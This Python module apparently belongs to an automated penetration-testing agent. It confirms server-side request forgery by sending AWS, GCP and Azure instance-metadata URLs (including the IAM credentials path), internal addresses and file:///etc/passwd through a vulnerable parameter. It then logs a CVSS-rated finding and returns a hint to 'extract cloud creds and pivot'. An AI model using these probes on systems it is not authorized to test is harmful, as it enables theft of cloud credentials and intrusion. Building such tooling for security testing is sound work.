"""ssrf_probe_cascade — confirm SSRF via 4-method cascade in code.

Methods (ordered by impact — highest impact first → operator-friendly):
  1. imds_aws    — http://169.254.169.254/latest/meta-data/iam/...
                   confirmed credentials lift severity to CVSS 9.6 (critical)
  2. imds_gcp    — http://metadata.google.internal/... + Metadata-Flavor header
                   confirmed creds → CVSS 9.6
  3. imds_azure  — http://169.254.169.254/metadata/... + Metadata: true header
                   confirmed creds → CVSS 9.6
  4. internal_range — 127.0.0.1, localhost, 10.0.0.1, 192.168.0.1, 172.16.0.1
                   reachable → CVSS 8.2 (high)
  5. file_scheme — file:///etc/passwd as the URL value
                   /etc/passwd content returned → CVSS 7.5 (high) — LFI via SSRF

A confirmed positive halts the cascade and writes the Finding.

OOB DNS canary is a planned extension (requires a controlled DNS server
in the operator's egress) — left as a v5.6 sprint, not v5.5.
"""
import re
import shlex
from dataclasses import dataclass
from typing import Final

from hellhound.agent.engine_steps import register_step
from hellhound.agent.engine_steps._context import StepContext
from hellhound.agent.engine_steps._finding import (
    EvidenceError,
    http_status_from,
    validate_finding,
)
from hellhound.agent.engine_steps._result import StepResult
from hellhound.vault.schema import (
    Evidence,
    Finding,
    HttpRequestEvidence,
    ObservationEvidence,
)

# AWS IMDS markers — the response is a directory listing with these
# keys when reachable; `ami-` shows up in instance-identity payloads.
_AWS_IMDS_MARKERS: Final = ("ami-id", "instance-id", "iam/", "security-credentials")
_AWS_IMDS_URLS: Final = (
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
)

# GCP IMDS markers — flat key/value or JSON tree under /computeMetadata/v1.
_GCP_IMDS_MARKERS: Final = ("computeMetadata", "instance/service-accounts", "project/project-id")
_GCP_IMDS_URL: Final = "http://metadata.google.internal/computeMetadata/v1/?recursive=true&alt=json"

# Azure IMDS markers.
_AZURE_IMDS_MARKERS: Final = ("vmId", "subscriptionId", "azEnvironment")
_AZURE_IMDS_URL: Final = (
    "http://169.254.169.254/metadata/instance?api-version=2021-12-13"
)

# Common internal-range targets to probe via the vulnerable parameter.
_INTERNAL_RANGE_TARGETS: Final = (
    "http://127.0.0.1/",
    "http://localhost/",
    "http://10.0.0.1/",
    "http://192.168.0.1/",
    "http://172.16.0.1/",
)

# /etc/passwd marker — same as LFI cascade.
_PASSWD_MARKER: Final = "root:x:0:0:"


@dataclass(frozen=True)
class _CascadeAttempt:
    method: str
    payload: str
    evidence_text: str
    succeeded: bool
    # Raw curl -i response body of the proving request, so the Finding can
    # carry the REAL HTTP status (via http_status_from) instead of a placeholder.
    raw_stdout: str = ""
    severity: float = 0.0
    cwe: str = "CWE-918"


def _resp_body(stdout: str) -> str:
    """Strip HTTP headers — take everything after the first blank line."""
    if "\r\n\r\n" in stdout:
        return stdout.split("\r\n\r\n", 1)[1]
    if "\n\n" in stdout:
        return stdout.split("\n\n", 1)[1]
    return stdout


def _resp_status(stdout: str) -> int | None:
    """Extract the HTTP status code from a curl -i response."""
    m = re.match(r"HTTP/[\d.]+\s+(\d{3})", stdout or "")
    return int(m.group(1)) if m else None


def _method_imds_aws(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """Try the AWS instance metadata service via the vulnerable param."""
    for imds_url in _AWS_IMDS_URLS:
        full = f"{target}{shlex.quote(imds_url) if False else imds_url}"
        resp = ctx.http("GET", full, timeout=8)
        body = _resp_body(resp.stdout or "")
        if any(marker in body for marker in _AWS_IMDS_MARKERS):
            preview = body[:300]
            return _CascadeAttempt(
                method="imds_aws",
                payload=imds_url,
                evidence_text=f"AWS IMDS reachable; preview: {preview!r}",
                succeeded=True,
                raw_stdout=resp.stdout or "",
                severity=9.6,
            )
    return None


def _method_imds_gcp(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """Try GCP metadata server (requires Metadata-Flavor header on the IMDS side)."""
    full = f"{target}{_GCP_IMDS_URL}"
    # We can't inject a header through the proxied request, but many SSRF
    # implementations do pass headers through. Send the marker just in case.
    resp = ctx.http("GET", full, headers={"Metadata-Flavor": "Google"}, timeout=8)
    body = _resp_body(resp.stdout or "")
    if any(marker in body for marker in _GCP_IMDS_MARKERS):
        return _CascadeAttempt(
            method="imds_gcp",
            payload=_GCP_IMDS_URL,
            evidence_text=f"GCP IMDS reachable; preview: {body[:300]!r}",
            succeeded=True,
            raw_stdout=resp.stdout or "",
            severity=9.6,
        )
    return None


def _method_imds_azure(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """Try Azure metadata service (requires the Metadata: true header)."""
    full = f"{target}{_AZURE_IMDS_URL}"
    resp = ctx.http("GET", full, headers={"Metadata": "true"}, timeout=8)
    body = _resp_body(resp.stdout or "")
    if any(marker in body for marker in _AZURE_IMDS_MARKERS):
        return _CascadeAttempt(
            method="imds_azure",
            payload=_AZURE_IMDS_URL,
            evidence_text=f"Azure IMDS reachable; preview: {body[:300]!r}",
            succeeded=True,
            raw_stdout=resp.stdout or "",
            severity=9.6,
        )
    return None


def _method_internal_range(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """Try common internal-range URLs; positive if any returns a 2xx with non-trivial body."""
    for internal in _INTERNAL_RANGE_TARGETS:
        full = f"{target}{internal}"
        resp = ctx.http("GET", full, timeout=8)
        status = _resp_status(resp.stdout or "")
        body = _resp_body(resp.stdout or "")
        if status is not None and 200 <= status < 400 and len(body) > 50:
            return _CascadeAttempt(
                method="internal_range",
                payload=internal,
                evidence_text=(
                    f"internal-range URL {internal} reachable; "
                    f"status={status}, body_len={len(body)}"
                ),
                succeeded=True,
                raw_stdout=resp.stdout or "",
                severity=8.2,
            )
    return None


def _method_file_scheme(
    ctx: StepContext, *, target: str, vector: str,
) -> _CascadeAttempt | None:
    """Try file:///etc/passwd via the URL parameter."""
    payload = "file:///etc/passwd"
    full = f"{target}{payload}"
    resp = ctx.http("GET", full, timeout=8)
    body = _resp_body(resp.stdout or "")
    if _PASSWD_MARKER in body:
        start = body.index(_PASSWD_MARKER)
        snippet = body[start : start + 200]
        return _CascadeAttempt(
            method="file_scheme",
            payload=payload,
            evidence_text=f"file:// scheme returned /etc/passwd: {snippet}",
            succeeded=True,
            raw_stdout=resp.stdout or "",
            severity=7.5,
        )
    return None


def _extract_host(url: str) -> str:
    m = re.match(r"https?://([^:/]+)", url)
    return m.group(1) if m else "unknown"


def _extract_port(url: str) -> int:
    m = re.match(r"https?://[^:/]+:(\d+)", url)
    if m:
        return int(m.group(1))
    return 443 if url.startswith("https://") else 80


_CVSS_VECTORS: Final[dict[float, str]] = {
    9.6: "AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N",   # IMDS creds — scope changed
    8.2: "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N",   # internal reachable
    7.5: "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",   # file read via SSRF
}


@register_step(
    name="ssrf_probe_cascade",
    description=(
        "Confirm SSRF via 5-method cascade: AWS / GCP / Azure IMDS, "
        "internal-range probing, and file:// scheme. "
        "Args: target (URL ending in the vulnerable param, e.g. "
        "'http://x/fetch?url='), vector (param name)."
    ),
    input_schema={
        "type": "object",
        "properties": {
            "target": {"type": "string"},
            "vector": {"type": "string"},
        },
        "required": ["target", "vector"],
    },
    default_timeout_s=120,
)
def step_ssrf_probe_cascade(ctx: StepContext) -> StepResult:
    """Cascade through 5 SSRF confirmation methods; return on first positive."""
    target = str(ctx.args.get("target", ""))
    vector = str(ctx.args.get("vector", ""))
    if not target or not vector:
        return StepResult(passed=False, message="target and vector required")

    methods = (
        _method_imds_aws,
        _method_imds_gcp,
        _method_imds_azure,
        _method_internal_range,
        _method_file_scheme,
    )
    tried: list[str] = []
    for fn in methods:
        try:
            attempt = fn(ctx, target=target, vector=vector)
        except Exception as exc:
            tried.append(f"{fn.__name__}:crashed({exc})")
            continue
        if attempt is None:
            tried.append(fn.__name__.replace("_method_", ""))
            continue
        if not attempt.succeeded:
            tried.append(attempt.method)
            continue

        cvss = attempt.severity
        cvss_vector = _CVSS_VECTORS.get(cvss, "AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N")
        # Real status parsed from the proving request's curl -i body — None when
        # no HTTP/x.y NNN line was captured, which fails the evidence bar below.
        real_status = http_status_from(attempt.raw_stdout)
        evidence: list[Evidence] = [
            ObservationEvidence(text=f"{attempt.method}: {attempt.evidence_text}"),
            HttpRequestEvidence(
                method="GET",
                url=f"{target}{attempt.payload}",
                status=real_status,
                excerpt=attempt.evidence_text[:200],
            ),
        ]
        try:
            finding = validate_finding(
                Finding(
                    id=ctx.vault.next_finding_id(),
                    title=f"SSRF in {vector} on {_extract_host(target)}",
                    host=_extract_host(target),
                    port=_extract_port(target),
                    cvss=cvss,
                    cwe=attempt.cwe,
                    cvss_vector=cvss_vector,
                    status="confirmed",
                    evidence=evidence,
                )
            )
        except EvidenceError as exc:
            # No reproducible HTTP status for this method → not a confirmation.
            # Record the failed attempt and keep cascading to the next method.
            tried.append(f"{attempt.method}:unverified({exc})")
            continue
        slug = re.sub(r"[^a-z0-9]+", "-", vector.lower()).strip("-")
        ctx.vault.write_note(
            path=f"findings/{finding.id}-ssrf-{slug}.md",
            model=finding,
            body=(
                f"# {finding.title}\n\n"
                f"Confirmed via `{attempt.method}` method (CVSS {cvss:.1f}).\n\n"
                f"## Payload\n```\n{attempt.payload}\n```\n\n"
                f"## Evidence\n```\n{attempt.evidence_text[:500]}\n```\n"
            ),
        )
        next_hint = (
            "extract cloud creds and pivot to the cloud control plane"
            if cvss >= 9.0
            else "enumerate internal services / read sensitive files"
        )
        return StepResult(
            passed=True,
            evidence=evidence,
            message=f"confirmed via {attempt.method} (CVSS {cvss:.1f})",
            finding_id=finding.id,
            next_hint=next_hint,
        )

    return StepResult(
        passed=False,
        message=f"all 5 SSRF methods failed; tried {tried}",
    )
